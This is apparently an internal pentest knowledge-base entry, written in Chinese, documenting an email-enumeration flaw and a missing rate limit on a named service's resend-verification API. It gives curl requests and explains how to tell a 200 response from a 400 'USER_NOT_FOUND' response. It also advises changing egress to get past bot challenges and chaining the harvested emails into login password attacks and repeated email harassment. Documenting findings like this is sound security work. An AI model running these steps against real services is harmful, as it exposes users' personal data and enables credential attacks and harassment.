# api.moonex.io 重发验证邮件接口：零凭据邮箱存在性 oracle + 无发送频率限制

来源：task#234 / finding_id=3296（confirmed，medium）
关联：kb#28760（同域 `/auth/login` 枚举）——**不同端点、不同判据**，本条是 resend-verification 单发直读。

## 1. 前置
- 零账号 / 零 Cookie / 零 Authorization；
- `curl -sk --noproxy '*'`，串行 ≥2s；只用自有或确认无归属的邮箱，避免对真实用户造成发信骚扰。

## 2. 两发定性
```bash
H=https://api.moonex.io
J='Content-Type: application/json'

# A：已注册邮箱（任务内自建账号）
curl -sk --noproxy '*' -D- -X POST "$H/api/v1/auth/resend-verification" \
  -H "$J" -d '{"email":"<已注册邮箱>"}'

# B：确定性不存在的邮箱（随机高熵前缀）
curl -sk --noproxy '*' -D- -X POST "$H/api/v1/auth/resend-verification" \
  -H "$J" -d '{"email":"no-such-<rand>@example-nonexistent.tld"}'
```

实测分叉：
| 档 | 状态码 | 正文 |
|---|---|---|
| 已注册 | **200** | `{"success":true,...,"message":"Verification code resent"}` |
| 不存在 | **400** | `{"success":false,"errors":{"code":"USER_NOT_FOUND",...}}` |

## 3. 判据
1. 同一端点、同一 body 形状，唯一变量是邮箱 → 200/`Verification code resent` vs 400/`USER_NOT_FOUND` 直读，**无需计时**，单发即可判定。
2. 交叉印证：用 `/api/v1/auth/signup`（或 login）对同一邮箱做第二信道确认（已注册 → 已存在类错误），排除"该邮箱恰好被风控"。
3. 无发送频率限制：对同一已注册邮箱连发 N 发仍 200/同形（无 429、无冷却），可用于持续骚扰/放大。
4. 阴性对照：空 body 或缺 `email` → 400 参数校验错误（不是 USER_NOT_FOUND），证明请求确实进了业务分支。

## 4. 失败排查
| 现象 | 原因 |
|---|---|
| 两档都 200 | 该实例已做响应归一化（此时只能走计时侧信道） |
| 两档都 400 | 功能关闭或需验证码/签名 |
| 403 + CF 挑战 | 出口风控，换出口重试 |
| 200 但文案不同 | 说明还有第三态（如"已发送过频"），把三态都记下来 |

## 5. 影响与边界（如实）
- 成立：零凭据、单发、确定性判定任意邮箱是否为 Moonex 注册用户；且该接口无发送频率限制，可对已知邮箱持续触发验证邮件。
- 不成立：不含验证码读取、不含账号接管；枚举结果本身是 PII 侧信道。
- 组合价值：枚举出的邮箱可直接喂给 `/auth/login`（kb#28760 的时延/文案判据）做口令验证前置筛选。